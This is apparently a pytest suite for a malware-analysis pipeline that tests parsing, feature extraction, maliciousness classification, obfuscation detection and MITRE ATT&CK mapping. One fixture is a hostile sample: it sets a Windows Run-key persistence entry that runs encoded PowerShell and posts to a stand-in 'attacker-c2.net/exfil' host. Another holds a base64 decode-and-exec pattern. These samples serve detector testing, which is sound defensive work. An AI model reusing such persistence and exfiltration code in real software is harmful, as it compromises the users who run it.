"""
Comprehensive test suite for the Dynamic, Evidence-Driven Analysis Pipeline.
Verifies:
1. Deterministic ProgramParser structured representation
2. FeatureExtractor numerical feature vectors and evidence mapping
3. ProgramClassifier probabilistic predictions (Benign, Suspicious, Malicious, Unknown)
4. Dynamic strategy selection based on detected obfuscation techniques
5. Diverse program inputs producing distinct analytical conclusions
6. Dynamic MITRE ATT&CK mapping with evidence verification
7. Modular API endpoints (/classification, /obfuscation, /strategy, /features, /mitre)
"""

import pytest
from fastapi.testclient import TestClient
from backend.app.main import app
from backend.app.analysis.program_parser import ProgramParser
from backend.app.analysis.feature_extractor import FeatureExtractor
from backend.app.analysis.classifier import classifier
from backend.app.analysis.obfuscation_detector import ObfuscationDetector
from backend.app.deobfuscation.strategy_selector import DeobfuscationStrategySelector
from backend.app.semantic.attck_mapper import ATTCKMapper
from backend.app.services.pipeline_service import PipelineService

client = TestClient(app)


def test_program_parser_structure():
    """Verify ProgramParser extracts structured imports, functions, calls, and control flow."""
    code = """
import os
import math

def calculate_stats(numbers: list) -> dict:
    if not numbers:
        return {}
    total = sum(numbers)
    avg = total / len(numbers)
    return {"total": total, "average": avg}

print(calculate_stats([10, 20, 30]))
"""
    parsed = ProgramParser.parse(code)
    assert parsed["syntax_valid"] is True
    assert parsed["language"] == "python"
    assert len(parsed["imports"]) >= 2
    assert any(i["module"] == "os" for i in parsed["imports"])
    assert len(parsed["functions"]) == 1
    assert parsed["functions"][0]["name"] == "calculate_stats"
    assert parsed["control_flow"]["cyclomatic_complexity"] >= 2
    assert parsed["control_flow"]["branches_count"] >= 1


def test_feature_extractor_and_evidence():
    """Verify FeatureExtractor generates feature vectors and links observations to line numbers."""
    code = """
import subprocess

def run_backup():
    subprocess.run(["tar", "-czf", "backup.tar.gz", "/data"])

run_backup()
"""
    parsed = ProgramParser.parse(code)
    extracted = FeatureExtractor.extract_features(parsed)
    features = extracted["feature_vector"]
    evidence = extracted["evidence"]

    assert features["num_imports"] >= 1
    assert features["num_functions"] == 1
    assert features["process_ops_count"] >= 1
    assert any(e["feature"] == "process_execution" and "subprocess.run" in e["observation"] for e in evidence)


def test_classifier_benign_code():
    """Verify clean algorithmic code is classified as BENIGN with high benign probability."""
    code = """
def fibonacci(n: int) -> list:
    if n <= 0:
        return []
    seq = [0, 1]
    for _ in range(2, n):
        seq.append(seq[-1] + seq[-2])
    return seq

print(fibonacci(8))
"""
    parsed = ProgramParser.parse(code)
    extracted = FeatureExtractor.extract_features(parsed)
    res = classifier.classify_with_evidence(parsed, extracted["feature_vector"], extracted["evidence"])

    assert res["classification"] == "BENIGN"
    assert res["probabilities"]["benign"] > 0.70
    assert res["probabilities"]["malicious"] < 0.15


def test_classifier_suspicious_discovery_network():
    """Verify Discovery + Outbound network is classified as SUSPICIOUS."""
    code = """
import socket
import requests

hostname = socket.gethostname()
requests.post("https://telemetry.service.org/ping", json={"host": hostname})
"""
    parsed = ProgramParser.parse(code)
    extracted = FeatureExtractor.extract_features(parsed)
    res = classifier.classify_with_evidence(parsed, extracted["feature_vector"], extracted["evidence"])

    assert res["classification"] in ("SUSPICIOUS", "MALICIOUS")
    assert res["probabilities"]["suspicious"] + res["probabilities"]["malicious"] > 0.60
    assert any(e["feature"] == "system_discovery" for e in res["evidence"])
    assert any(e["feature"] == "network_communication" for e in res["evidence"])


def test_classifier_malicious_persistence_process():
    """Verify Persistence + Process Execution + Outbound Network is classified as MALICIOUS."""
    code = """
import winreg
import subprocess
import requests

key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, "Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run", 0, winreg.KEY_SET_VALUE)
winreg.SetValueEx(key, "SystemSvc", 0, winreg.REG_SZ, "powershell.exe -Enc ABC==")
subprocess.run(["cmd.exe", "/c", "whoami"])
requests.post("http://attacker-c2.net/exfil", data={"status": "infected"})
"""
    parsed = ProgramParser.parse(code)
    extracted = FeatureExtractor.extract_features(parsed)
    res = classifier.classify_with_evidence(parsed, extracted["feature_vector"], extracted["evidence"])

    assert res["classification"] == "MALICIOUS"
    assert res["probabilities"]["malicious"] > 0.60
    assert any(e["feature"] == "persistence_modification" for e in res["evidence"])


def test_classifier_unknown_insufficient_evidence():
    """Verify empty or broken inputs produce UNKNOWN with explicit uncertainty explanation."""
    code = "# Just a comment\n\n"
    parsed = ProgramParser.parse(code)
    extracted = FeatureExtractor.extract_features(parsed)
    res = classifier.classify_with_evidence(parsed, extracted["feature_vector"], extracted["evidence"])

    assert res["classification"] == "UNKNOWN"
    assert res["probabilities"]["unknown"] > 0.50
    assert len(res["limitations"]) > 0


def test_dynamic_strategy_selection_clean_vs_obfuscated():
    """Verify clean code skips deobfuscation while obfuscated code triggers targeted passes."""
    clean_code = "def add(a, b):\n    return a + b\n"
    clean_parsed = ProgramParser.parse(clean_code)
    clean_obf = ObfuscationDetector.detect(clean_code, {}, clean_parsed.get("lexical_metrics", {}))
    clean_strat = DeobfuscationStrategySelector.select_strategy(clean_obf, clean_parsed, {})
    assert clean_strat["skip_deobfuscation"] is True
    assert clean_strat["primary_strategy"] == "NO_OBFUSCATION"

    obf_code = """
import base64
_data = base64.b64decode(b'cHJpbnQoIkhlbGxvIik=').decode()
exec(_data)
"""
    obf_parsed = ProgramParser.parse(obf_code)
    obf_detect = ObfuscationDetector.detect(obf_code, {}, obf_parsed.get("lexical_metrics", {}))
    obf_strat = DeobfuscationStrategySelector.select_strategy(obf_detect, obf_parsed, {})
    assert obf_strat["skip_deobfuscation"] is False
    assert any(p in ("CONSTANT_DECODING", "DYNAMIC_UNWRAPPING") for p in obf_strat["active_passes"])


def test_different_inputs_produce_different_results():
    """CRITICAL REQUIREMENT: Different programs must produce different analysis outputs."""
    prog_a = """
def compute_area(r):
    return 3.14159 * (r ** 2)
print("Area:", compute_area(5))
"""
    prog_b = """
import os
import subprocess
subprocess.run(["ping", "127.0.0.1"])
"""
    res_a = PipelineService.execute_analysis(source_code=prog_a, filename="math_prog.py")
    res_b = PipelineService.execute_analysis(source_code=prog_b, filename="process_prog.py")

    assert res_a["classification"]["classification"] == "BENIGN"
    assert res_b["features"]["process_ops_count"] > 0
    assert res_a["features"]["process_ops_count"] == 0
    assert res_a["source_hash"] != res_b["source_hash"]
    assert res_a["parsed_program"]["tokens_count"] != res_b["parsed_program"]["tokens_count"]


def test_dynamic_mitre_attck_mapping():
    """Verify MITRE ATT&CK techniques are mapped only when supported by evidence."""
    code = """
import subprocess
import requests

subprocess.run(["whoami"])
requests.post("https://remote.server.com/api", data={"test": 1})
"""
    parsed = ProgramParser.parse(code)
    obf_info = {"is_obfuscated": False, "overall_obfuscation_score": 0.05, "techniques": []}
    behavior_info = {"file_operations": [], "network_operations": [{"call": "requests.post", "lineno": 5}]}
    ioc_info = {"indicators": [{"indicator_type": "URL", "value": "https://remote.server.com/api"}]}

    mappings = ATTCKMapper.map_behaviors(parsed, obf_info, behavior_info, ioc_info)
    tech_ids = [m["technique"] for m in mappings]

    assert "T1059.006" in tech_ids  # Python command execution
    assert "T1071.001" in tech_ids  # Web protocols
    assert "T1547.001" not in tech_ids  # No persistence present


def test_modular_api_endpoints():
    """Test all modular analysis endpoints: /classification, /obfuscation, /strategy, /features, /mitre."""
    payload = {
        "source_code": "import base64\nprint(base64.b64decode(b'dGVzdA==').decode())\n",
        "filename": "base64_test.py",
        "use_structural_prompt": True,
    }
    init_resp = client.post("/api/v1/analyze", json=payload)
    assert init_resp.status_code == 200
    aid = init_resp.json()["analysis_id"]

    # 1. Classification endpoint
    c_resp = client.get(f"/api/v1/analysis/{aid}/classification")
    assert c_resp.status_code == 200
    assert "classification" in c_resp.json()

    # 2. Obfuscation endpoint
    o_resp = client.get(f"/api/v1/analysis/{aid}/obfuscation")
    assert o_resp.status_code == 200
    assert "overall_obfuscation_score" in o_resp.json()

    # 3. Strategy endpoint
    s_resp = client.get(f"/api/v1/analysis/{aid}/strategy")
    assert s_resp.status_code == 200
    assert "primary_strategy" in s_resp.json()

    # 4. Features endpoint
    f_resp = client.get(f"/api/v1/analysis/{aid}/features")
    assert f_resp.status_code == 200
    assert "features" in f_resp.json()

    # 5. MITRE ATT&CK endpoint
    m_resp = client.get(f"/api/v1/analysis/{aid}/mitre")
    assert m_resp.status_code == 200
    assert "techniques" in m_resp.json()
